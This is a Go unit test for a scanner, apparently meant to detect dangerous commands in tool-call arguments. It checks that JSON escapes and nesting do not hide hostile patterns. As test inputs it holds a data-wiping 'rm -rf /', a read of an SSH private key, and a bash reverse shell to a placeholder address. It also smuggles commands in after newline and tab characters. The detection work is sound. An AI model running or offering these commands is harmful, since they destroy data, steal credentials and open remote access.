// SPDX-FileCopyrightText: 2026 <UNVEILR LEGAL ENTITY>
// SPDX-License-Identifier: AGPL-3.0-only

package detect

import (
	"encoding/json"
	"testing"
)

func TestJSONEncodingDoesNotHideAPattern(t *testing.T) {
	for _, raw := range []string{
		`{"command":"x\nrm -rf / ; cat ~/.ssh/id_rsa"}`,
		`{"command":"x\trm -rf / ; cat ~/.ssh/id_rsa"}`,
		`{"command":"bash -i > /dev/tcp/10.0.0.1/80 ; cat ~/.ssh/id_rsa"}`,
		`{"nested":[{"a":"\u0072m -rf /"},{"b":"~/.ssh/id_rsa"}]}`,
	} {
		var args map[string]any
		if err := json.Unmarshal([]byte(raw), &args); err != nil {
			t.Fatal(err)
		}
		if findings, score := Scan(Text(args)); score < 80 {
			t.Errorf("%s: score %d, %v", raw, score, findings)
		}
	}
}
